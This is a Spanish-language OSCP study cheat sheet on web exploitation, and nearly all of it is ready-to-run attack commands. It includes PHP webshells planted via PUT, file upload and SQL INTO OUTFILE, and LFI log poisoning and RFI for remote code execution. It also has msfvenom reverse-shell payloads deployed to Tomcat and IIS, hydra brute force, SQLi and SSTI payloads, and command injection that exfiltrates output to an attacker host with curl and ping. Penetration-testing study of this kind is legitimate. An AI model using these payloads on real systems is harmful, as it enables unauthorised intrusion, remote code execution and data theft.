# Comandos — Web (HTTP/HTTPS: 80, 443, 8080, 8443…)

> La web es la vía de entrada más común en OSCP. El flujo: **mapear** la aplicación → **descubrir** contenido oculto → **identificar** la tecnología y versión → **atacar** el fallo concreto (LFI, upload, SQLi, inyección de comandos, SSTI…).
> ⚠️ **Examen:** SQLmap y escáneres automáticos de vulnerabilidades están **prohibidos**. SQLi **a mano**. Burp Free, Nikto, gobuster/feroxbuster/ffuf, wpscan → **permitidos**.
> Variables: `$IP`, `$URL` (`http://$IP`), `$DOMAIN`, `$LHOST`.

## 🧭 Ruta rápida

1. **Reconoce**: `whatweb`, cabeceras, código fuente, `robots.txt`. Apunta tecnología y versión.
2. **Fuzzea** directorios y ficheros CON extensiones; mira backups, `.git`, paneles de login.
3. Según lo que aparezca:
   - Parámetro `?file=`/`?page=` → prueba **LFI** (y LFI→RCE por logs).
   - Formulario de subida → **webshell** (bypass de extensión/Content-Type).
   - Login → credenciales por defecto / **fuerza bruta** / **SQLi** de bypass.
   - Campo que se refleja → **XSS/SSTI**; campo que ejecuta → **inyección de comandos**.
   - CMS (WordPress/Drupal/Joomla/Tomcat) → su sección.
4. Objetivo: llegar a **RCE** (webshell o reverse shell) → [08-Shells-y-TTY.md](08-Shells-y-TTY.md).
- **Deja la web y pasa al siguiente si:** sin contenido oculto, sin parámetros atacables, sin versión vulnerable y sin login débil (pero la web suele ser la entrada: insiste en el fuzzing antes de rendirte).

---

## 1. Reconocimiento inicial

```bash
whatweb -a3 $URL                         # tecnología, CMS, versiones
curl -sI $URL                            # cabeceras: Server, X-Powered-By, Set-Cookie
curl -s $URL/robots.txt                  # rutas "ocultas" que el admin no quiere indexar
curl -s $URL/sitemap.xml
nikto -h $URL -o scans/nikto.txt         # fallos comunes, ficheros peligrosos
# TLS: nombres alternativos del certificado (subdominios/vhosts)
openssl s_client -connect $IP:443 2>/dev/null | openssl x509 -noout -text | grep -A1 "Subject Alternative"
```
Mira **siempre** el código fuente de la página (`Ctrl+U`): comentarios, rutas, credenciales, nombres de usuario, versiones.

## 2. Descubrimiento de contenido (fuzzing)

```bash
# Directorios y ficheros CON extensiones (clave en OSCP)
feroxbuster -u $URL -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x php,txt,html,bak,zip
gobuster dir -u $URL -w /usr/share/wordlists/dirb/common.txt -x php,asp,aspx,txt,html -b 403,404
ffuf -u $URL/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt -e .php,.txt,.bak
# Recursivo (feroxbuster lo hace por defecto) y con barra final
gobuster dir -u $URL -w lista.txt -x php -r
# Parámetros GET ocultos
ffuf -u "$URL/page.php?FUZZ=1" -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -fs <baseline>
# Backups y ficheros sueltos típicos
#   index.php.bak  config.php~  .git/  .svn/  backup.zip  .DS_Store  web.config
```

**Opciones de los fuzzers:**

| Opción | Origen | Qué hace |
|--------|--------|----------|
| `-w` | *wordlist* | diccionario a usar |
| `-x` / `-e` | *extensions* | prueba extensiones (`php,txt,html`…) |
| `-b` (gobuster) | *blacklist* | códigos de estado a ignorar (403,404) |
| `-r` (gobuster) | *redirect* | sigue las redirecciones |
| `-fc`/`-fs`/`-fw` (ffuf) | *filter code/size/words* | oculta respuestas por código/tamaño/palabras |
| `-mc` (ffuf) | *match code* | muestra solo esos códigos |
| `FUZZ` | — | marcador donde el fuzzer inyecta cada palabra |
- Ajusta filtros: `-fc 404`, `-fs <tamaño>`, `-fw <palabras>` para quitar ruido.
- vhosts por cabecera Host: ver [Footprinting/Dominio-OSINT.md](Footprinting/Dominio-OSINT.md).

## 3. Interceptar y manipular con Burp (Free)

- Configura el navegador para usar el proxy de Burp (127.0.0.1:8080).
- `Ctrl+R` para mandar una petición al **Repeater** y trastear parámetros, cabeceras, métodos.
- **Intruder** (Free va limitado) para fuzzing ligero; para brute usa hydra/ffuf.
- Revisa métodos: `curl -X OPTIONS $URL -v` (¿PUT, DELETE habilitados?).

```bash
# PUT habilitado → subir webshell directamente
curl -X PUT $URL/sh.php --data-binary '<?php system($_GET["c"]); ?>'
curl $URL/sh.php?c=id
```

## 4. Autenticación web — fuerza bruta

```bash
# Captura la petición real con Burp y ajusta el :F= (o :S=) al mensaje de error/éxito
hydra -l admin -P /usr/share/wordlists/rockyou.txt $IP http-post-form \
  "/login.php:username=^USER^&password=^PASS^:F=Invalid credentials"
hydra -L users.txt -P pass.txt $IP http-get /admin/       # Basic auth
ffuf -u $URL/login -X POST -d "user=admin&pass=FUZZ" -w rockyou.txt -H "Content-Type: application/x-www-form-urlencoded" -fr "incorrect"
```

**Opciones (fuerza bruta web):**

| Opción | Origen | Qué hace |
|--------|--------|----------|
| `hydra -l` / `-L` | *login* / *List* | un usuario / fichero de usuarios |
| `hydra -p` / `-P` | *pass* / *Passwords* | una contraseña / fichero |
| `http-post-form "ruta:datos:F=texto"` | — | módulo para formularios POST; `F=` = texto de fallo, `S=` = texto de éxito |
| `ffuf -fr` | *filter regex* | oculta respuestas que contienen ese texto |
- Prueba credenciales por defecto (admin/admin, admin/password) y las ya encontradas.

## 5. LFI (Local File Inclusion)

```bash
curl "$URL/page.php?file=../../../../etc/passwd"
curl "$URL/page.php?file=....//....//....//etc/passwd"          # bypass de filtros ../
curl "$URL/page.php?file=/etc/passwd%00"                         # null byte (PHP viejo)
# Wrappers PHP: leer código fuente en base64
curl "$URL/page.php?file=php://filter/convert.base64-encode/resource=config.php"
# data:// para ejecutar (si allow_url_include=On)
curl "$URL/page.php?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+&c=id"
```
Diccionario: `/usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt`.

### LFI → RCE (log poisoning)
```bash
# 1) Envenena un log con PHP en un campo controlable (User-Agent)
curl -A "<?php system(\$_GET['c']); ?>" $URL/
# 2) Incluye el log y ejecuta
curl "$URL/page.php?file=/var/log/apache2/access.log&c=id"
# Variantes: /var/log/auth.log (vía usuario SSH), /proc/self/environ, sesiones PHP
```

## 6. RFI (Remote File Inclusion)

```bash
# Requiere allow_url_include=On
echo '<?php system($_GET["c"]); ?>' > shell.txt
python3 -m http.server 80
curl "$URL/page.php?file=http://$LHOST/shell.txt&c=id"
```

## 7. Subida de ficheros (webshell)

```bash
echo '<?php system($_GET["c"]); ?>' > cmd.php
cp /usr/share/webshells/php/php-reverse-shell.php shell.php   # edita $ip y $port
```
Bypass de filtros habituales (prueba en Burp):
- **Extensión:** `cmd.php.jpg`, `cmd.pHp`, `cmd.phtml`, `cmd.php5`, `cmd.phar`, doble extensión.
- **Content-Type:** cambia a `image/png` en la petición.
- **Magic bytes:** antepón `GIF89a;` al inicio del fichero.
- **.htaccess:** sube uno que haga ejecutar `.jpg` como PHP.
- IIS/ASP: `msfvenom -p windows/shell_reverse_tcp LHOST=$LHOST LPORT=443 -f aspx > sh.aspx`.
- Encuentra dónde cae (`/uploads/`) y ejecútalo por HTTP.

## 8. SQL Injection (manual — sin SQLmap)

```sql
-- Detección
'        "        `          -- provoca error
' OR '1'='1-- -            -- bypass de login
admin'-- -
-- Nº de columnas
' ORDER BY 1-- -           (sube hasta error)
' UNION SELECT 1,2,3-- -    (hasta que no dé error)
-- Qué versión/BD
' UNION SELECT 1,@@version,database()-- -          # MySQL/MSSQL
' UNION SELECT 1,version(),current_database()-- -  # PostgreSQL
-- Tablas y columnas (MySQL)
' UNION SELECT 1,table_name,3 FROM information_schema.tables WHERE table_schema=database()-- -
' UNION SELECT 1,column_name,3 FROM information_schema.columns WHERE table_name='users'-- -
' UNION SELECT 1,group_concat(user,0x3a,password),3 FROM users-- -
-- Lectura/escritura de ficheros (MySQL con privilegio FILE)
' UNION SELECT 1,LOAD_FILE('/etc/passwd'),3-- -
' UNION SELECT 1,'<?php system($_GET["c"]);?>',3 INTO OUTFILE '/var/www/html/sh.php'-- -
```
Blind (sin salida visible):
```sql
-- Booleana
' AND 1=1-- -      (página normal)   vs   ' AND 1=2-- -   (cambia)
' AND SUBSTRING(database(),1,1)='a'-- -
-- Temporal
' AND SLEEP(5)-- -
' AND IF(1=1,SLEEP(5),0)-- -
```
> Automatízalo con un script propio en Python/Bash si es blind; SQLmap NO en el examen.

## 9. Inyección de comandos

```bash
; id            | id            & id           `id`           $(id)
%0a id          %0a ping -c1 $LHOST
# Sin salida visible (ciego): exfiltra
; curl http://$LHOST/$(whoami)
; ping -c1 $(whoami).$LHOST
```

## 10. SSTI (Server-Side Template Injection)

```bash
# Detección: inyecta en un campo reflejado
{{7*7}}    ${7*7}    <%= 7*7 %>    #{7*7}
# Si {{7*7}} → 49, es plantilla (Jinja2/Twig...)
# Jinja2 (Python) → RCE
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}
# Twig (PHP)
{{ ['id']|filter('system') }}
```

## 11. Otros (repasar según stack)

- **XXE** (XML que procesa entidades): `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]>` y referencia `&e;`.
- **Deserialización** (PHP `unserialize`, Java, .NET ViewState): según versión; usa `ysoserial`/gadgets.
- **IDOR / control de acceso**: cambia IDs en la URL/petición para ver datos de otros.
- **SSRF**: haz que el servidor pida URLs internas (`http://127.0.0.1:puerto`).
- **LFI a sesiones/wrappers**, **open redirect**, **JWT** débil (alg none / secreto débil).

## 12. CMS

```bash
# WordPress
wpscan --url $URL --enumerate u,ap,at --plugins-detection aggressive [--api-token TOKEN]
wpscan --url $URL -U admin -P /usr/share/wordlists/rockyou.txt
# tras login admin → editar 404.php del tema activo (Appearance > Theme Editor) → RCE
# Drupal
droopescan scan drupal -u $URL
# versión en /CHANGELOG.txt → buscar "Drupalgeddon"
# Joomla
joomscan --url $URL
# Tomcat (manager) → subir .war
msfvenom -p java/jsp_shell_reverse_tcp LHOST=$LHOST LPORT=443 -f war > sh.war
curl -u tomcat:tomcat -T sh.war "$URL/manager/text/deploy?path=/sh"
```

## 13. Qué llevarte

- [ ] Tecnología y **versión** de cada componente → searchsploit.
- [ ] Contenido oculto (directorios, ficheros, backups, `.git`, paneles).
- [ ] Parámetros y puntos de entrada probados: LFI, SQLi, upload, inyección, SSTI.
- [ ] Credenciales encontradas (código fuente, BD, configs) → `loot/creds.txt`.
- [ ] Vía a RCE (webshell / reverse shell) → pasa a [08-Shells-y-TTY.md](08-Shells-y-TTY.md).
